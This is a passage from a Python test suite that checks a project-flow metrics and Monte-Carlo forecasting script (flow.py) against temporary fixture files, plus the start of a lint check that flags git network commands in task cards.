        "WORKLOG.md": "".join(f"## {i} | 2026-01-01T{t}:00+00:00 | {r} | x\n" for i, t, r in (("T-001", "10:00", "FAIL"), ("T-001", "10:30", "PASS"), ("T-002", "11:00", "PASS"), ("T-003", "12:00", "STOP"))),
        "backups/task-start.d/T-002.json": '{"t0": "2026-01-01T10:50:00+0000"}\n',
        "QUESTIONS.md": "## Q-001 | 2026-01-01T09:00:00+0000 | OPEN\nANSWER Q-001 2026-01-03 a (x)\n## Q-002 | 2026-01-02T09:00:00+0000 | OPEN\n",
    })
    rc, o = flow(full, "--today", "2026-01-03")
    check("f1 flow.py: STEPS/MODULES/WORKLOG/QUESTIONS fixture prints the measured steps, cards and questions lines (last row of a step wins; fail = FAIL+STOP; fpy by first row; cycle from task-start.d t0) and ends FLOW OK",
          rc == 0 and "FLOW steps total=4 accepted=1 open=1 blocked=1 obsolete=1 pct=33.3 unsized_modules=1\n" in o
          and "FLOW cards rows=4 fail=2 fpy=0.33 cycle_p50_min=10.0\n" in o and "FLOW questions open=1 latency_p50_days=2\n" in o and o.endswith("FLOW OK\n"), o)
    rc, o = flow(mk("empty", {}))
    check("f2 flow.py: a project with no register prints MISSING <metric>: <reason> for steps, cards and questions, no FLOW <metric> line, exit 0, last line FLOW OK (no value invented)",
          rc == 0 and all(f"MISSING {m}: no " in o for m in ("steps", "cards", "questions")) and "FLOW steps" not in o and "FLOW cards" not in o and o.endswith("FLOW OK\n"), o)
    rc, o = flow(mk("zero", {"STEPS.md": row("S-01", "2026-01-01", "OBSOLETE"), "WORKLOG.md": "## T-001 | 2026-01-01T10:00:00+00:00 | PASS | x\n", "QUESTIONS.md": "## Q-001 | 2026-01-01T09:00:00+0000 | OPEN\n"}))
    check("f3 flow.py: zero denominators print n/a or UNMEASURED, never 0 (pct with only OBSOLETE steps, latency with no answered question, cycle with no task-start record)",
          "pct=n/a" in o and "latency_p50_days=n/a" in o and "cycle_p50_min=UNMEASURED" in o and "unsized_modules=n/a" in o and "MISSING unsized_modules: no MODULES.md" in o, o)
    before = sorted(q.relative_to(full).as_posix() for q in full.rglob("*") if q.is_file())
    rc, o = flow(full, "--write")
    after = sorted(q.relative_to(full).as_posix() for q in full.rglob("*") if q.is_file())
    fl = (full / ".hermes/plans/FLOW_latest.md").read_text(encoding="utf-8") if (full / ".hermes/plans/FLOW_latest.md").is_file() else ""
    check("f4 flow.py --write: creates only .hermes/plans/FLOW_latest.md (generated header, same lines as stdout); every other file is untouched",
          rc == 0 and sorted(set(after) - set(before)) == [".hermes/plans/FLOW_latest.md"] and set(before) <= set(after)
          and fl.startswith("<!-- WRITER: tools/flow.py | GENERATED:") and fl.endswith(o), (after, fl[:80]))
    rc, o = flow(full, first=None)
    check("f5 flow.py: without the stats word it prints usage and exits 2", rc == 2 and o.startswith("usage: flow.py stats"), (rc, o))
    import sqlite3
    ledger = "- AUD-01 | HIGH | a | OPEN\n- AUD-02 | MED | b | OPEN\n- AUD-03 | CRIT | c | OPEN\n- AUD-04 | LOW | d | FIXED\n- AUD-05 | LOW | e |\n### 2026-01-02 STATUS AUD-03 FIXED | g\n"
    fbk = "## 2026-01-01 | F-01 | a | OPEN\n## 2026-01-01 | F-02 | b | AUTOMATED\n## 2026-01-02 | F-03 | c | OPEN\n## 2026-01-03 | status F-03 | APPLIED\n"
    rc, o = flow(mk("qual", {"AUDIT_LEDGER.md": ledger, "ARCHITECT_FEEDBACK.md": fbk}))
    rc2, o2 = flow(full)
    check("g1 flow.py quality (PLAN 32.2): open findings by severity from the defining row only (a STATUS line is a candidate pair, never an override), a defining row without a status is counted in aud_nostatus, F-NNN open/automated counts; no ledger file -> MISSING quality, no line",
          "FLOW quality aud_open_def=1/1/1/0 aud_nostatus=1 aud_candidates=1/1 f_open=1 f_automated=1\n" in o and "MISSING aud_def" not in o
          and "MISSING quality: no AUDIT_LEDGER.md or ARCHITECT_FEEDBACK.md" in o2 and "FLOW quality" not in o2, (o, o2))

    def db(name, rows):
        p = work / f"flow_{name}.db"
        con = sqlite3.connect(p)
        con.execute("create table sessions (input_tokens integer, output_tokens integer, cache_read_tokens integer, estimated_cost_usd real, cost_source text, actual_cost_usd real)")
        con.executemany("insert into sessions values (?, ?, 0, ?, ?, ?)", rows)
        con.commit()
        con.close()
        return p

    a, b, n = db("a", [(100, 50, None, None, None), (10, 5, None, None, None)]), db("b", [(1, 2, 0.5, "official_docs_snapshot", None), (3, 4, 0.25, "official_docs_snapshot", None)]), db("n", [(None, None, None, None, None)])
    rc, o = flow(full, "--db", f"a={a}", "--db", f"b={b}", "--db", f"n={n}", "--db", f"gone={work / 'no.db'}")
    rc2, o2 = flow(full)
    check("g2 flow.py cost: tokens = input + output per --db; est_usd only over priced rows (PLAN 47.6), unpriced rows are named in a MISSING line; a file that is absent or holds no token counts is MISSING, never 0; no --db -> MISSING cost",
          "FLOW cost a tokens=165\n" in o and "MISSING cost a: 2 sessions unpriced" in o and "FLOW cost b tokens=10 est_usd=0.75 sources=official_docs_snapshot:2\n" in o and "MISSING cost b" not in o
          and "MISSING cost n: no session row with token counts" in o and "MISSING cost gone: no such file" in o and "FLOW cost n" not in o and "MISSING cost: no --db given" in o2, (o, o2))
    rc, o = flow(full, "--today", "2026-01-05")
    rc2, o2 = flow(full, "--today", "2026-01-04")
    check("g3 flow.py author-wait: a question open more than 2 days at --today is an ACTION and the last line counts it (FLOW ACTIONS 1); at exactly 2 days it is silent and the last line is FLOW OK",
          "FLOW ACTION author-wait Q-002 open 3 days\n" in o and o.endswith("FLOW ACTIONS 1\n") and "author-wait" not in o2 and o2.endswith("FLOW OK\n"), (o, o2))
    import datetime as _dt
    d0 = _dt.date(2026, 2, 1)
    dd = lambda k: (d0 + _dt.timedelta(days=k)).isoformat()
    sr = [f"| S-{k:02d} | {dd(k)} | PLANNED | M-01 | x |\n" for k in range(1, 16)] + [f"| S-{k:02d} | {dd(k + (1 if k <= 4 else 10))} | ACCEPTED | M-01 | x |\n" for k in range(1, 8)]
    sr0 = [f"| S-01 | {dd(1)} | PLANNED | M-01 | x |\n", f"| S-01 | {dd(1)} | ACCEPTED | M-01 | x |\n"]
    rc, o = flow(mk("grow", {"STEPS.md": "".join(sr)}))
    rc2, o2 = flow(mk("zero_lead", {"STEPS.md": "".join(sr0)}))
    check("g4 flow.py scope-growth and right-size: 15 planned days with 7 accepted steps (lead 1,1,1,1,10,10,10) fire both ACTIONs with their measured numbers; lead p50 of 0 days prints right-size n/a, retro accepts are excluded, fewer than 14 active days is MISSING scope-growth",
          "FLOW ACTION scope-growth arrival_p50=1 >= acceptance_p50=0 over 17 active days\n" in o and "FLOW ACTION right-size lead_p85=10 / lead_p50=1 days over 7 accepted steps (retro accepts excluded)\n" in o and o.endswith("FLOW ACTIONS 2\n")
          and "FLOW right-size n/a (p50 0) over 1 accepted steps" in o2 and "MISSING scope-growth: 1 active days < 14" in o2 and "ACTION" not in o2, (o, o2))
    wlg = "".join(f"## T-{k:03d} | 2026-01-01T10:00:00+00:00 | {'FAIL' if k in (10, 11, 12) else 'PASS'} | x\n" for k in range(1, 13))
    kd = work / "flow_kit"
    (kd / "p").mkdir(parents=True, exist_ok=True)
    (kd / "selftest.py").write_text('BUDGETS = [\n    ("p/A.md", 100), ("p/B.md", 100),\n]\n', encoding="utf-8", newline="\n")
    (kd / "p/A.md").write_text("x" * 99, encoding="utf-8", newline="")
    (kd / "p/B.md").write_text("x" * 98, encoding="utf-8", newline="")
    rc, o = flow(mk("cq", {"WORKLOG.md": wlg}), "--selftest", str(kd / "selftest.py"))
    rc2, o2 = flow(mk("cq2", {"WORKLOG.md": wlg[:wlg.index("## T-003")]}))
    check("g5 flow.py card-quality and prompt-budget: 7 PASS of the last 10 card ids is an ACTION (fpy=0.70), a prompt at 99 of 100 chars is an ACTION and 98 of 100 is not, no --selftest is MISSING prompt-budget, fewer than 10 card ids is MISSING card-quality",
          "FLOW ACTION card-quality fpy=0.70 over the last 10 card ids\n" in o and "FLOW ACTION prompt-budget p/A.md 99/100 chars\n" in o and "p/B.md" not in o and o.endswith("FLOW ACTIONS 2\n")
          and "MISSING prompt-budget: no --selftest <path> given" in o2 and "MISSING card-quality: 2 card ids < 10" in o2, (o, o2))

    # h: S-106 (PLAN 32.2 / 32.4 / 33.2 / 47.6) - the rules the g checks above did not pin
    def steps(leads, ev=None):
        return "".join(f"| S-{k:02d} | {dd(1)} | PLANNED | M-01 | x |\n| S-{k:02d} | {dd(1 + L)} | ACCEPTED | M-01 | {(ev or {}).get(k, 'x')} |\n" for k, L in enumerate(leads, 1))

    rc, o4 = flow(mk("h1a", {"STEPS.md": steps([0, 1, 2, 3])}))
    rc, o6 = flow(mk("h1b", {"STEPS.md": steps([0, 1, 2, 3, 4, 5])}))
    check("h1 flow.py percentile (PLAN 32.4): p(q) = sorted[min(n-1, round(q*(n-1)))], half to even: leads [0,1,2,3] give p50/p85 2/3, [0,1,2,3,4,5] give 2/4 (round(2.5) = 2, not 3); the rule is named once as `FLOW rule pct=round-half-even(q*(n-1))`",
          "FLOW lead_time all p50/p85=2/3 over 4 excluding_retro p50/p85=2/3 over 4 (0 retro accepts excluded)\n" in o4 and "FLOW lead_time all p50/p85=2/4 over 6" in o6
          and o4.count("FLOW rule pct=round-half-even(q*(n-1))\n") == 1, (o4, o6))
    rc, o = flow(mk("h2", {"STEPS.md": "".join(f"| S-{k:02d} | {dd(k)} | PLANNED | M-01 | x |\n| S-{k:02d} | {dd(k)} | ACCEPTED | M-01 | x |\n" for k in range(1, 15))}))
    check("h2 flow.py scope-growth: arrival p50 equal to acceptance p50 over 14 active days fires (>=), with the p50 of PLAN 32.4",
          "FLOW ACTION scope-growth arrival_p50=1 >= acceptance_p50=1 over 14 active days\n" in o and o.endswith("FLOW ACTIONS 1\n"), o)
    rc, o3 = flow(mk("h3a", {"STEPS.md": steps([1, 1, 1, 1, 3, 3, 3])}))
    rc, o35 = flow(mk("h3b", {"STEPS.md": steps([2, 2, 2, 2, 7, 7, 7])}))
    check("h3 flow.py right-size: p85/p50 exactly 3 (3/1) is silent, 3.5 (7/2) fires with its numbers",
          "ACTION right-size" not in o3 and "FLOW ACTION right-size lead_p85=7 / lead_p50=2 days over 7 accepted steps (retro accepts excluded)\n" in o35, (o3, o35))
    w8 = "".join(f"## T-{k:03d} | 2026-01-01T10:00:00+00:00 | {'FAIL' if k in (10, 11) else 'PASS'} | x\n" for k in range(1, 13))
    rc, o = flow(mk("h4", {"WORKLOG.md": w8}))
    rc2, o2 = flow(mk("h4b", {"WORKLOG.md": w8.replace("T-009 | 2026-01-01T10:00:00+00:00 | PASS", "T-009 | 2026-01-01T10:00:00+00:00 | FAIL")}))
    check("h4 flow.py card-quality: 8 first-PASS of the last 10 card ids (fpy 0.80) is silent, 7 of 10 (0.70, the next value a 10-id window can give) fires",
          "card-quality" not in o and "FLOW ACTION card-quality fpy=0.70 over the last 10 card ids\n" in o2, (o, o2))
    led5 = "- AUD-01 | HIGH | a | OPEN\n### 2026-01-02 AUD-02 | MED | b | OPEN\n| AUD-03 | LOW | c | AUTHOR |\n### 2026-01-03 AUD-04 heading without a pipe\nSTATUS AUD-01 FIXED\nAUD-05 | CRIT | learn-style row without a dash | OPEN\n"
    rc, o = flow(mk("h5", {"AUDIT_LEDGER.md": led5, "ARCHITECT_FEEDBACK.md": "## 2026-01-01 | F-01 | a | APPLIED\n"}))
    check("h5 flow.py quality shapes (PLAN 32.2): dash, dated-heading and table rows define a finding (severity/status read after the matched prefix); a heading with no pipe and a learn-style row without `- ` define nothing and are named in MISSING aud_def; a STATUS line is counted as a candidate pair and never overrides the defining status",
          "FLOW quality aud_open_def=0/1/1/0 aud_nostatus=0 aud_candidates=2/2 f_open=0 f_automated=0\n" in o and "MISSING aud_def: no definition row (2 ids: AUD-04, AUD-05)\n" in o, o)
    ret = "### ARCH-ACCEPT 2026-01-01 retro S-01 S-02\n### ARCH-ACCEPT 2026-01-02 after T-001\n"
    ev6 = {1: "AUDIT_LEDGER.md:1", 2: "AUDIT_LEDGER.md:1", 3: "AUDIT_LEDGER.md:2", 4: "AUDIT_LEDGER.md:2"}
    rc, o = flow(mk("h6", {"STEPS.md": steps([5, 6, 0, 0], ev6), "AUDIT_LEDGER.md": ret}))
    check("h6 flow.py right-size (PLAN 32.2 marker, 33.2): accepts whose cited ledger line has `###`, `ARCH-ACCEPT`, `retro` as words 1, 2, 4 are excluded and counted; clean p50 of 0 prints `right-size n/a (p50 0)` and fires nothing",
          "FLOW lead_time all p50/p85=5/6 over 4 excluding_retro p50/p85=0/0 over 2 (2 retro accepts excluded)\n" in o and "FLOW right-size n/a (p50 0) over 2 accepted steps\n" in o and "ACTION right-size" not in o, o)
    pr = mk("h7", {"gate_output/a.txt": "$ x\nOK\n", "gate_output/b.txt": "$ x\nFAILED (failures=1)\n", "gate_output/c.txt": "no header\nFAILED (failures=1)\n"})
    pn = mk("h7n", {"gate_output/a.txt": "$ x\nOK\n"})
    (pr / "tools").mkdir(exist_ok=True)
    (pr / "tools/kit.env").write_text("X=1\nFAIL_REGEX=(?m)^FAILED \nY=2\n", encoding="utf-8", newline="\n")
    rc, o = flow(pr)
    rc2, o2 = flow(pn)
    check("h7 flow.py runs (PLAN 32.2): of the `$ `-headed gate files one red and one green give `red=1`, a file without the header is not a gate file, the regex is read from tools/kit.env at run time; no kit.env -> MISSING runs",
          "FLOW runs gate_files=2 red=1 fail_copies=0 (lower bound)\n" in o and "MISSING runs: no FAIL_REGEX in tools/kit.env" in o2 and "FLOW runs" not in o2, (o, o2))
    # S-124 (PLAN 57): kills flow.py fail_copies missing / counted through rglob (gate_files would be 3) / `(lower bound)` dropped / copies counted as runs (red would be 3)
    pf = mk("h7b", {"gate_output/a.txt": "$ x\nFAILED (failures=1)\n", "gate_output/fail/a.20261207T010101.txt": "$ x\nFAILED (failures=1)\n",
                    "gate_output/fail/a.20261207T010102.txt": "$ x\nFAILED (failures=1)\n"})
    (pf / "tools").mkdir(exist_ok=True)
    (pf / "tools/kit.env").write_text("FAIL_REGEX=(?m)^FAILED \n", encoding="utf-8", newline="\n")
    rc, o = flow(pf)
    check("h7b flow.py runs (S-124): one red a.txt plus two copies in gate_output/fail/ -> `gate_files=1 red=1 fail_copies=2 (lower bound)` (copies are neither gate files nor runs, the count is not a total, and the h7 fixture without a fail/ directory printed fail_copies=0)",
          "FLOW runs gate_files=1 red=1 fail_copies=2 (lower bound)\n" in o, o)
    h8 = [(10, 5, 1.25, "official_docs_snapshot", None), (1, 1, 9.0, "none", None), (1, 1, None, None, None)]
    rc, o = flow(full, "--db", f"h={db('h8', h8)}")
    rc2, o2 = flow(full, "--db", f"h={db('h8b', h8 + [(1, 1, 2.0, 'provider_models_api', 3.5)])}")
    check("h8 flow.py cost (PLAN 47.6): est_usd sums only rows with an estimate and a cost_source other than none (1.25, not 10.25), MISSING names the unpriced rows (2), the token `cost=` never appears, actual_usd appears only when a row carries one",
          "FLOW cost h tokens=19 est_usd=1.25 sources=official_docs_snapshot:1\n" in o and "MISSING cost h: 2 sessions unpriced\n" in o and " cost=" not in o and "actual_usd" not in o
          and "FLOW cost h tokens=21 est_usd=3.25 sources=official_docs_snapshot:1,provider_models_api:1 actual_usd=3.50\n" in o2 and "MISSING cost h: 2 sessions unpriced\n" in o2, (o, o2))

    # h9-h11: S-115 (PLAN 51) - pins of three flow.py rules the h1..h8 checks left open (AUD-130)
    fb9 = "## 2026-01-01 | F-01 | a | APPLIED\n"
    rc, o9 = flow(mk("h9", {"AUDIT_LEDGER.md": "- AUD-90 | MED | a | OPEN\n- AUD-90 | LOW | b | FIXED\n", "ARCHITECT_FEEDBACK.md": fb9}))
    check("h9 flow.py quality (PLAN 32.2): the FIRST defining row of an id wins; AUD-90 defined `MED | OPEN` and later `LOW | FIXED` is counted MED open (0/0/1/0), not LOW fixed",
          "FLOW quality aud_open_def=0/0/1/0 aud_nostatus=0 " in o9, o9)
    rc, o10 = flow(mk("h10", {"AUDIT_LEDGER.md": "- AUD-91 | HIGH | a | OPEN | FIXED\n", "ARCHITECT_FEEDBACK.md": fb9}))
    check("h10 flow.py quality (PLAN 32.2): the FIRST status cell of a defining row wins; AUD-91 holding `OPEN` before `FIXED` is counted HIGH open (0/1/0/0)",
          "FLOW quality aud_open_def=0/1/0/0 aud_nostatus=0 " in o10, o10)
    h11 = [(10, 5, 1.25, "official_docs_snapshot", None), (1, 1, 9.0, "none", None)]
    rc, o11 = flow(full, "--db", f"h={db('h11', h11)}")
    check("h11 flow.py cost (PLAN 47.6): exactly one unpriced row (cost_source none) beside one priced row prints `MISSING cost h: 1 sessions unpriced` and est_usd counts the priced row only",
          "FLOW cost h tokens=17 est_usd=1.25 sources=official_docs_snapshot:1\n" in o11 and "MISSING cost h: 1 sessions unpriced\n" in o11, o11)


def section_forecast(work):
    """M-23 (2.9.7, S-71): flow.py forecast prints the Monte-Carlo ETA from the STEPS.md (PLANNED, ACCEPTED) pairs of the last <= 28 active days (k1-k10; every expected value is closed form, independent of the RNG)."""
    import datetime
    FLW, py = KIT / "payload/tools/flow.py", sys.executable
    ids = iter(range(1, 100000))

    def rows(pairs, obs=0, ret=0):
        out, d0 = [], datetime.date(2026, 1, 1)
        for i, (p, a) in enumerate(pairs):
            d = (d0 + datetime.timedelta(days=i)).isoformat()
            ev = [("PLANNED", "x")] * p + [("ACCEPTED", "AUDIT_LEDGER.md:1" if j < ret else "x") for j in range(a)] + [("OBSOLETE", "x")] * obs
            out += [f"| S-{next(ids):05d} | {d} | {e} | M-01 | {c} |\n" for e, c in ev]
        return out

    def fc(name, pairs=None, today=None, extra=(), obs=0, ret=0, ledger=None, order=None, first="forecast"):
        p = work / f"fc_{name}"
        (p / ".hermes/plans").mkdir(parents=True, exist_ok=True)
        if pairs:
            rs = rows(pairs, obs, ret)
            (p / ".hermes/plans/STEPS.md").write_text("".join(order(rs) if order else rs), encoding="utf-8", newline="\n")
        if ledger:
            (p / ".hermes/plans/AUDIT_LEDGER.md").write_text(ledger, encoding="utf-8", newline="\n")
        td = today or (datetime.date(2026, 1, 1) + datetime.timedelta(days=len(pairs or [0]) - 1)).isoformat()
        r = subprocess.run([py, "-I", "-B", str(FLW), first, str(p), "--today", td, *extra], capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=300)
        return r.returncode, r.stdout

    RULE = "FORECAST rule pct=round-half-even(q*(n-1)) seed=20261204 trials=10000 cap=365 window<=28\n"
    rc, o = fc("k1", [(1, 2)] * 28)
    check("k1 flow.py forecast: 28 days each (P=1, A=2) converge in exactly 28 active days (open 28, no draw can differ); frozen scope needs 14; active_ratio 1.00; the first line is the rule line",
          rc == 0 and o.startswith(RULE) and "FORECAST open=28 pct=66.7 window=28 eta_p50_days=28 eta_p85_days=28 frozen_scope_p85_days=14 diverged=0.00 active_ratio=1.00 " in o and o.endswith("CALIBRATED\n"), o)
    rc, o = fc("k2", [(2, 1)] * 28)
    check("k2 flow.py forecast: 28 days each (P=2, A=1) never converge: both etas DIVERGES, diverged=1.00, frozen scope 56 days (open 56 / A 1)",
          rc == 0 and "FORECAST open=56 pct=33.3 window=28 eta_p50_days=DIVERGES eta_p85_days=DIVERGES frozen_scope_p85_days=56 diverged=1.00 active_ratio=1.00 " in o, o)
    rc, o = fc("k3", [(4, 4), (1, 1)] * 14)
    check("k3 flow.py forecast (coupling trap): P and A of a day are ONE draw; days (4,4) and (1,1) never change `open`, so DIVERGES with diverged=1.00 (independent draws of P and A would converge often)",
          rc == 0 and "FORECAST open=70 " in o and " eta_p50_days=DIVERGES eta_p85_days=DIVERGES " in o and " diverged=1.00 " in o, o)
    rc, o = fc("k4a", [(1, 1)] * 28, obs=1)
    rc2, o2 = fc("k4b", [(1, 2)] * 28, ret=1, ledger="### ARCH-ACCEPT 2026-01-01 retro x\n")
    check("k4 flow.py forecast (OBSOLETE and retro traps): (a) a day (P=1, A=1) plus one OBSOLETE row is still (1,1) -> DIVERGES; (b) a day (P=1, A=2) whose second ACCEPTED row cites a retro ledger line is (1,1) -> DIVERGES",
          rc == 0 and "FORECAST open=28 " in o and " eta_p50_days=DIVERGES " in o and " diverged=1.00 " in o
          and rc2 == 0 and "FORECAST open=28 " in o2 and " eta_p50_days=DIVERGES " in o2 and " diverged=1.00 " in o2, (o, o2))
    mixed = [(2, 1), (0, 2), (1, 1), (3, 0), (1, 3), (0, 1), (2, 2), (1, 0), (0, 3), (1, 2)] * 2
    rc, o = fc("k5a", mixed)
    rc2, o2 = fc("k5b", mixed)
    rc3, o3 = fc("k5c", mixed, order=lambda r: r[::-1])
    rc4, o4 = fc("k5d", mixed, order=lambda r: r[1::2] + r[::2])
    check("k5 flow.py forecast: a mixed fixture run twice prints byte-equal stdout, and the same rows written in reversed or interleaved order print the same stdout (fixed seed, sorted window, no hash order)",
          rc == rc2 == rc3 == rc4 == 0 and "FORECAST open=22 " in o and o == o2 == o3 == o4, (o, o2, o3, o4))
    rc, o = fc("k6a")
    rc2, o2 = fc("k6b", [(0, 1)] * 5)
    rc3, o3 = fc("k6c", [(1, 1)] * 3, extra=("--write",))
    rc4, o4 = fc("k6d", [(1, 2)] * 3, today="2026-01-05")
    check("k6 flow.py forecast edges: no STEPS.md -> only `MISSING forecast: ...`, exit 0; open 0 -> every eta 0, diverged 0.00; `forecast --write` -> usage (starts `usage: flow.py stats`), exit 2; 3 active days with --today 2 days later -> span 5, active_ratio 0.60, etas = ceil(d*5/3)",
          rc == 0 and o == "MISSING forecast: no STEPS.md under .hermes/plans\n"
          and rc2 == 0 and "FORECAST open=0 pct=100.0 window=5 eta_p50_days=0 eta_p85_days=0 frozen_scope_p85_days=0 diverged=0.00 active_ratio=1.00 " in o2
          and rc3 == 2 and o3.startswith("usage: flow.py stats")
          and rc4 == 0 and "FORECAST open=3 pct=66.7 window=3 eta_p50_days=5 eta_p85_days=5 frozen_scope_p85_days=4 diverged=0.00 active_ratio=0.60 " in o4, (o, o2, o3, o4))


    # k7-k10: S-71 b - backtest, --backtest, --pace, --client
    rc, o = fc("k7a", [(1, 2)] * 30)
    rc2, o2 = fc("k7b", [(1, 2)] * 21)
    rc3, o3 = fc("k7c", [(1, 2)] * 15)
    rc4, o4 = fc("k7d", [(1, 2)] * 30, extra=("--backtest",))
    check("k7 flow.py forecast backtest: 30 days (1,2) -> range(14, 24) = 10 cutoffs, every band 14-14 and every actual 14 -> `BACKTEST cutoffs=10 hit=10 rate=1.00` before the FORECAST line, which ends CALIBRATED; 21 days -> cutoffs=1 UNCALIBRATED; 15 days -> `cutoffs=0 hit=0 rate=n/a` UNCALIBRATED; without --backtest no cutoff line",
          rc == 0 and o.split("\n")[1] == "BACKTEST cutoffs=10 hit=10 rate=1.00" and o.split("\n")[2].startswith("FORECAST open=") and o.endswith(" CALIBRATED\n") and not o.endswith(" UNCALIBRATED\n") and "BACKTEST cutoff=" not in o
          and rc2 == 0 and "BACKTEST cutoffs=1 hit=1 rate=1.00\n" in o2 and o2.endswith(" UNCALIBRATED\n")
          and rc3 == 0 and "BACKTEST cutoffs=0 hit=0 rate=n/a\n" in o3 and o3.endswith(" UNCALIBRATED\n")
          and rc4 == 0 and o4.count("band=14-14 actual=14 HIT\n") == 10, (o, o2, o3, o4))
    p8 = work / "fc_k8a"
    rc, o = fc("k8a", [(1, 0)] * 21)
    b8 = sorted(q.relative_to(p8).as_posix() for q in p8.rglob("*") if q.is_file())
    rc, o = fc("k8a", [(1, 0)] * 21, extra=("--pace", "7"))
    a8 = sorted(q.relative_to(p8).as_posix() for q in p8.rglob("*") if q.is_file())
    rc2, o2 = fc("k8a", [(1, 0)] * 21, extra=("--pace", "2.5"))
    bad = [fc("k8a", [(1, 0)] * 21, extra=("--pace", v))[0] for v in ("0", "x", "-3")] + [fc("k8a", [(1, 0)] * 21, extra=("--pace", "7", "--client"))[0], fc("k8a", [(1, 0)] * 21, extra=("--pace", "7"), first="stats")[0]]
    check("k8 flow.py forecast --pace: open 21 at --pace 7 prints only `FORECAST ASSUMED pace=7 per week open=21 eta_days=21` (2.5 -> ceil(147/2.5) = 59) and writes no file; --pace 0, x, -3, `--pace 7 --client` and `stats --pace 7` -> usage, exit 2",
          rc == 0 and o == "FORECAST ASSUMED pace=7 per week open=21 eta_days=21\n" and a8 == b8
          and rc2 == 0 and o2 == "FORECAST ASSUMED pace=2.5 per week open=21 eta_days=59\n" and bad == [2] * 5, (o, o2, bad, b8, a8))
    p9 = work / "fc_k9"
    fc("k9", [(1, 2)] * 28)
    b9 = sorted(q.relative_to(p9).as_posix() for q in p9.rglob("*") if q.is_file())
    rc, o = fc("k9", [(1, 2)] * 28, extra=("--client",))
    a9 = sorted(q.relative_to(p9).as_posix() for q in p9.rglob("*") if q.is_file())
    f9 = p9 / ".hermes/plans/FORECAST_latest.md"
    t9 = f9.read_text(encoding="utf-8") if f9.is_file() else ""
    check("k9 flow.py forecast --client: creates only .hermes/plans/FORECAST_latest.md (generated header; measurement date 2026-01-28 is the only date; pct 66.7; range 28-28; `Calibration: CALIBRATED`); every other file untouched",
          rc == 0 and sorted(set(a9) - set(b9)) == [".hermes/plans/FORECAST_latest.md"] and set(b9) <= set(a9)
          and t9.startswith("<!-- WRITER: tools/flow.py forecast --client | GENERATED: never edit by hand (LAW-10) -->\n") and re.findall(r"\d{4}-\d\d-\d\d", t9) == ["2026-01-28"]
          and "Measurement date: 2026-01-28\n" in t9 and ": 66.7\n" in t9 and "calendar days: 28-28\n" in t9 and "Calibration: CALIBRATED\n" in t9, (a9, ascii(t9)))
    rc, o = fc("k10", [(1, 2)] * 20 + [(1, 0)] * 10, extra=("--backtest",))
    cl = [x for x in o.split("\n") if x.startswith("BACKTEST cutoff=")]
    m10 = re.search(r"^BACKTEST cutoffs=(\d+) hit=(\d+) ", o, re.M)
    check("k10 flow.py forecast --backtest: one `BACKTEST cutoff=<date> band=<lo>-<hi> actual=<n> HIT|MISS` line per cutoff (10), their HIT count equals hit=; cutoff 2026-01-15 (days 14-19 accept 2, day 20 accepts 0) is `band=14-14 actual=12 MISS`, cutoff 2026-01-16 is `actual=10 MISS`",
          rc == 0 and len(cl) == 10 and bool(m10) and m10.group(1) == "10" and all(x.endswith((" HIT", " MISS")) for x in cl) and sum(x.endswith(" HIT") for x in cl) == int(m10.group(2))
          and cl[0] == "BACKTEST cutoff=2026-01-15 band=14-14 actual=12 MISS" and cl[1] == "BACKTEST cutoff=2026-01-16 band=14-14 actual=10 MISS", o)

    # k11-k14: S-116 - pins of the PLAN 53.3 rules (AUD-132): calibration threshold, history window, band percentile, diverged sort + RNG golden
    rc, o = fc("k11", [(1, 2)] * 27 + [(1, 0)] * 3, today="2026-02-01")
    check("k11 flow.py forecast calibration boundary: 27 days (1,2) then 3 days (1,0) -> `BACKTEST cutoffs=10 hit=7 rate=0.70` and the FORECAST line ends CALIBRATED (hit * 10 >= 7 * cutoffs holds at exactly 70 percent)",
          rc == 0 and "BACKTEST cutoffs=10 hit=7 rate=0.70\n" in o and o.endswith(" CALIBRATED\n") and not o.endswith(" UNCALIBRATED\n"), o)
    rc, o = fc("k12", [(1, 0)] * 3 + [(1, 2)] * 37, today="2026-02-11", extra=("--backtest",))
    cl12 = [x for x in o.split("\n") if x.startswith("BACKTEST cutoff=")]
    check("k12 flow.py forecast backtest history window: 3 days (1,0) then 37 days (1,2) -> the last three cutoffs (2026-02-01, -02, -03) see only the last 28 days (no A=0 day), so each is `band=14-14 actual=14 HIT`",
          rc == 0 and cl12[-3:] == ["BACKTEST cutoff=2026-02-01 band=14-14 actual=14 HIT", "BACKTEST cutoff=2026-02-02 band=14-14 actual=14 HIT", "BACKTEST cutoff=2026-02-03 band=14-14 actual=14 HIT"], o)
    rc, o = fc("k13", [(1, 0)] * 5 + [(1, 2)] * 30, today="2026-02-06", extra=("--backtest",))
    check("k13 flow.py forecast backtest band percentile: 5 days (1,0) then 30 days (1,2) -> cutoff 2026-01-29 prints `band=10-14 actual=14 HIT` (lower band edge is the 15th percentile of 10000 seven-day sums)",
          rc == 0 and "BACKTEST cutoff=2026-01-29 band=10-14 actual=14 HIT\n" in o, o)
    rc, o = fc("k14", [(2, 1), (0, 2), (1, 1), (3, 0), (1, 3), (0, 1), (2, 2), (1, 0), (0, 3), (1, 2), (5, 1), (0, 4)] * 4, today="2026-02-19")
    check("k14 flow.py forecast RNG golden: a 48-day mixed fixture prints `BACKTEST cutoffs=28 hit=28 rate=1.00` and the exact FORECAST line (eta_p50 147, eta_p85 231, frozen scope 43, diverged=0.01 - a diverged run sorts last, not first - CALIBRATED); pins these golden numbers only, not how the generator is built or used",
          rc == 0 and "BACKTEST cutoffs=28 hit=28 rate=1.00\n" in o
          and "FORECAST open=64 pct=55.6 window=28 eta_p50_days=147 eta_p85_days=231 frozen_scope_p85_days=43 diverged=0.01 active_ratio=0.93 CALIBRATED\n" in o, o)


def section_lint_git(work):
    """K-01 (2.9.3): card-lint L33 sees `git` with option prefixes before clone / fetch / pull."""
    G = new_project(work, "lintgit")
    R = LINT_CARD_ROTE.replace("T-050", "T-099")
    ROW2 = '| 2 | `timeout --signal=KILL 30 bash -o pipefail -c \'python3 -c "print(1)" | tail -1\'` | `1` |'
    (G / ".hermes/plans/cards").mkdir(parents=True, exist_ok=True)

    def l33(cmd):
        (G / ".hermes/plans/cards/T-099.md").write_bytes(R.replace(ROW2, f"| 2 | `{cmd}` | `ok` |").encode("utf-8"))
        _rc, out = aw(G, "card-lint", "T-099")
        return any("L33" in ln and "network" in ln for ln in out.splitlines())

    hit = [l33(c) for c in ("git -c core.autocrlf=false clone C:/x y", "git -C d fetch", "git clone C:/x y", "git -C d pull --ff-only")]
